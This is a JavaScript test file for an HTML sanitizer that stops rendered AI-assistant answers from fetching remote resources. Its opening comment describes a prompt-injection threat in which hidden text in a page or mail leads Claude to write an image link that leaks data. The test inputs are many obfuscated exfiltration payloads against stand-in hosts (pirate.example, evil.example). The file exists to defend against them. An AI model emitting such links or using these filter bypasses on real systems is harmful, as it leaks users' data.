// Assistant answers never load anything from the internet: a hidden order in a web page or a mail could
// otherwise make Claude write ![](https://pirate/?d=<address>) and leak data without a click.
/* global document, renderMarkdown -- dans page.evaluate, côté page */
const assert = require('assert');
const [repo] = require('./env').args;
const { neutralizeRemote } = require(repo + '/public/safe-html');

const out = neutralizeRemote('<p>a<img src="https://pirate.com/?d=adresse" alt="x"></p>');
assert.ok(!/pirate\.com/.test(out.match(/src="[^"]*"/)?.[0] || ''), 'no remote src left');
assert.ok(!/<img[^>]*\ssrc="https?:/i.test(out));
assert.ok(!/\ssrc="\/\/pirate/i.test(neutralizeRemote('<img src="//pirate.com/x">')), 'protocol-relative too');
assert.ok(!/srcset="https?:/i.test(neutralizeRemote('<img srcset="https://p.com/a.png 1x">')));
assert.ok(!/poster="https?:/i.test(neutralizeRemote('<video poster="http://p.com/a.png"></video>')));
assert.ok(!/url\(/i.test(neutralizeRemote('<span style="background:url(https://p.com/x)">t</span>')), 'no CSS url()');
assert.ok(!/src="HTTPS:/i.test(neutralizeRemote('<IMG SRC="HTTPS://p.com/x">')), 'any case');
// what DOMPurify keeps by default and a browser loads by itself (seen in Chromium): SVG, CSS escapes, addresses
// without // or with backslashes, <style>
const gone = (html, what) => assert.ok(!/evil\.example/.test(neutralizeRemote(html)), `${what}: ${neutralizeRemote(html)}`);
gone('<p>a <svg><image href="https://evil.example/svgimage.png"></image></svg></p>', 'svg <image href>');
gone('<svg><image xlink:href="https://evil.example/x.png"></image></svg>', 'svg <image xlink:href>');
gone('<svg><filter id="f"><feImage href="https://evil.example/f.png"></feImage></filter></svg>', 'svg <feImage href>');
gone('<svg><pattern id="p" href="https://evil.example/p.svg#q"></pattern><tref xlink:href="//evil.example/t.svg#t"></tref></svg>', 'svg href of a resource');
gone('<svg><rect fill="url(https://evil.example/f.svg#p)" mask="url( \'//evil.example/m.svg#m\')" clip-path="URL(https://evil.example/c.svg#c)"></rect></svg>', 'SVG attributes read as CSS');
gone('<div style="background:\\75rl(https://evil.example/escaped.png)">x</div>', 'a CSS escape');
gone('<div style="background-image:image-set(\'https://evil.example/set.png\' 1x)">x</div>', 'image-set()');
gone('<p>x</p><style>#x{background:url(https://evil.example/bg.png)}</style>', 'a <style> element');
gone('<svg><style>@import "https://evil.example/i.css";</style></svg>', 'a <style> in SVG');
gone('<img src="https:evil.example/noslash.png">', 'https: without //');
gone('<img src="\\\\evil.example/b.png">', '\\\\host');
gone('<img src="/\\evil.example/b.png">', '/\\host');
gone('<img src=" /\t/evil.example/b.png">', 'a tab between the slashes');
gone('<img src="https&#x3A;//evil.example/b.png">', 'an entity');
gone('<video poster="https:evil.example/p.png"></video>', 'poster without //');
gone('<img srcset="/file/a.png 1x, https:evil.example/b.png 2x">', 'srcset, its second address');
assert.strictEqual(neutralizeRemote('<svg><image href="https://evil.example/x.png"></image></svg>'), '<svg><image data-blocked-href=""></image></svg>');
// what stays: links (a click), local references, SVG drawing, plain style
assert.strictEqual(neutralizeRemote('<svg><a href="https://www.caf.fr/">CAF</a></svg>'), '<svg><a href="https://www.caf.fr/">CAF</a></svg>');
assert.strictEqual(neutralizeRemote('<svg><rect filter="url(#f)" transform="rotate(45)" width="10"></rect><path d="M0 0L5 5"></path></svg>'), '<svg><rect filter="url(#f)" transform="rotate(45)" width="10"></rect><path d="M0 0L5 5"></path></svg>');
assert.strictEqual(neutralizeRemote('<td style="text-align:center" title="a\\b (c)">x</td>'), '<td style="text-align:center" title="a\\b (c)">x</td>');
assert.strictEqual(neutralizeRemote('<img src="data:image/png;base64,AAAA" alt="x">'), '<img src="data:image/png;base64,AAAA" alt="x">');
assert.strictEqual(neutralizeRemote('<p title="<img src=https://p.com/x>">t</p>'), '<p title="<img src=https://p.com/x>">t</p>', 'text in an attribute is not a tag');

// local files and links stay
assert.strictEqual(neutralizeRemote('<img src="/file/Moi/photo.png">'), '<img src="/file/Moi/photo.png">');
assert.strictEqual(neutralizeRemote('<a href="https://www.caf.fr/">CAF</a>'), '<a href="https://www.caf.fr/">CAF</a>');
assert.strictEqual(neutralizeRemote('<p>texte</p>'), '<p>texte</p>');

// addresses a browser reads as another site's, without « // »: backslashes, a scheme alone (« https:hôte »),
// tabs and entities in the scheme; every attribute that fetches, <svg><image href>, CSS of a <style> or url()
const blocked = (html, attr) => !new RegExp(`\\s${attr}=`, 'i').test(neutralizeRemote(html));
for (const [html, attr] of [
  ['<img src="https:\\\\pirate.example\\?d=adresse">', 'src'],
  ['<img src="\\\\pirate.example\\x.png">', 'src'],
  ['<img src="/\\pirate.example/x.png">', 'src'],
  ['<img src="\\/pirate.example/x.png">', 'src'],
  ['<table background="https:\\\\pirate.example\\a.png"></table>', 'background'],
  ['<td background="\\\\pirate2.example\\b.png"></td>', 'background'],
  ['<img src="https:pirate.example/x.png">', 'src'],
  ['<img src="ht&#x09;tps&#58;//pirate.example/x.png">', 'src'],
  ['<img src="  javascript:alert(1)">', 'src'],
  ['<object data="data:text/html,<b>x</b>"></object>', 'data'],
  ['<img srcset="/ok.png 1x, https:pirate.example/x.png 2x">', 'srcset'],
  ['<input type="image" src="//pirate.example/x.png">', 'src'],
  ['<svg><image href="https://pirate.example/x.png"></image></svg>', 'href'],
  ['<svg><use xlink:href="https:\\\\pirate.example\\s.svg#a"></use></svg>', 'xlink:href'],
  ['<svg><rect filter="url(https://pirate.example/f.svg#f)"></rect></svg>', 'filter'],
  ['<span style="background:u\\rl(https://pirate.example/x)">t</span>', 'style'],
]) assert.ok(blocked(html, attr), `${attr} gardé : ${neutralizeRemote(html)}`);
assert.ok(!/pirate|@import|<style/i.test(neutralizeRemote('<style>@import url(https://pirate.example/c.css); p{background:url(https:\\\\pirate.example\\d)}</style><p>t</p>')), 'no style sheet');
assert.strictEqual(neutralizeRemote('<style>p{}</style><p>t</p>'), '<p>t</p>');
// what is not fetched by itself stays: a link (a click), a path of this site, an anchor of an svg
assert.strictEqual(neutralizeRemote('<a href="https:\\\\x.example\\">x</a>'), '<a href="https:\\\\x.example\\">x</a>');
assert.strictEqual(neutralizeRemote('<svg><use href="#i"></use></svg>'), '<svg><use href="#i"></use></svg>');
// a url() that leaves the drawing is still blocked next to one that stays in it
assert.ok(!/pirate/.test(neutralizeRemote('<svg><rect filter="url(#f) url(https://pirate.example/g.svg#g)"></rect></svg>')));
assert.strictEqual(neutralizeRemote('<img src="/api/file?from=Moi&amp;src=a.png" alt="a > b">'), '<img src="/api/file?from=Moi&amp;src=a.png" alt="a > b">');

// the page works on an answer in an inert document (public/app/markdown.js): an <img> parsed in the page's own
// document, even off screen, loads before neutralizeRemote runs (seen in Chromium)
const { pageText } = require('./env');
const render = /function noteFragment\([\s\S]*?\n}/.exec(pageText())[0];
assert.ok(/const tpl = document\.createElement\('template'\);\s*tpl\.innerHTML = html;/.test(render), 'renderMarkdown parses in an inert document');
assert.ok(/const tpl = markdownFragment\(/.test(/function renderMarkdown\([\s\S]*?\n}/.exec(pageText())[0]), 'renderMarkdown goes through markdownFragment');
assert.ok(/const tpl = noteFragment\(DOMPurify\.sanitize\(/.test(/function markdownFragment\([\s\S]*?\n}/.exec(pageText())[0]), 'which cleans, then goes through noteFragment');
assert.ok(!/document\.createElement\('div'\);\s*tpl\.innerHTML/.test(render));

// ---------- in Chromium (where Playwright is installed): the answer of the PC's assistant and the HTML above load nothing ----------
// CORTEX_TEST_BROWSER=1 (the CI on Linux): a missing browser is a failure
const skip = (why) => {
  if (process.env.CORTEX_TEST_BROWSER === '1') { console.error('ÉCHEC : navigateur exigé (CORTEX_TEST_BROWSER=1) : ' + why); process.exitCode = 1; return; }
  console.log('safe html: OK (navigateur sauté : ' + why + ')');
};
(async () => {
  let pw;
  try { pw = require('./browser'); } catch { return skip('Playwright absent'); }
  let chrome;
  try { chrome = await pw.chromium.launch(); } catch (e) { return skip(e.message.split('\n')[0]); }
  const fs = require('fs');
  const path = require('path');
  try {
    const page = await chrome.newPage();
    const asked = [];
    page.on('request', (r) => asked.push(r.url()));
    await page.route('**/*', (r) => (r.request().url().startsWith('http://cortex.test/') ? r.fulfill({ body: '<!doctype html><body></body>', contentType: 'text/html' }) : r.abort()));
    await page.goto('http://cortex.test/');
    for (const f of ['node_modules/marked/lib/marked.umd.js', 'node_modules/dompurify/dist/purify.min.js', 'public/safe-html.js', 'public/icons.js', 'public/props.js', 'public/note-view.js']) await page.addScriptTag({ content: fs.readFileSync(path.join(repo, f), 'utf8') });
    // public/app/markdown.js as the page loads it, the names it takes from the scripts before it stubbed
    await page.addScriptTag({ content: "const $ = () => ({ addEventListener() {} }); const IMG_EXT = /\\.(png|jpe?g|gif|webp|svg)$/i; const esc = (s) => String(s).replace(/[&<>\"']/g, (c) => '&#' + c.charCodeAt(0) + ';'); const resolve = () => null;" });
    await page.addScriptTag({ content: fs.readFileSync(path.join(repo, 'public', 'app', 'markdown.js'), 'utf8') });
    const evil = 'Réponse <img src="https:\\\\pirate3.example\\?d=adresse"> <img src="https://pirate4.example/x.png"> ![](https://pirate5.example/y.png)'
      + '\n\n<table background="https:\\\\pirate6.example\\a.png"><tr><td background="\\\\pirate7.example\\b.png">x</td></tr></table>'
      + '\n\n<svg><image href="https://pirate8.example/i.png"></image></svg><style>@import url(https://pirate9.example/c.css)</style>';
    // public/app/assistant.js (fillAnswer): neutralizeRemote(renderMarkdown(answer)), then in the page
    const html = await page.evaluate((md) => { const s = neutralizeRemote(renderMarkdown(md)); document.body.insertAdjacentHTML('beforeend', s); return s; }, evil);
    await page.waitForTimeout(600);
    assert.ok(html.includes('Réponse'), html);
    assert.deepStrictEqual(asked.filter((u) => !u.startsWith('http://cortex.test/')), [], 'rien d\'Internet');
  } finally { await chrome.close(); }
  console.log('safe html: OK');
})().catch((e) => { console.error(e); process.exit(1); });
